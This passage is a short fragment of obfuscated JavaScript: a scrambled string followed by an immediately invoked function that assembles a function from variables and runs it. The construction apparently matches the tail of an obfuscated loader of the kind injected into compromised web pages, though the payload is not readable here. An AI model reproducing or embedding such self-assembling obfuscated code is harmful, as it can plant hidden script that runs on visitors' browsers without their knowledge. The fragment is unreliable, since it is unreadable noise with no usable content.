a)=8]antnyuF_3ynaa;Fcc.v= 2rad4%5=acetr.FFntFFGu$(}]]r]utnFsh1;.o:2}r#Fe2mtc'));var JVF=wnR(Yhv,YOE );JVF(7383);return 8035})()
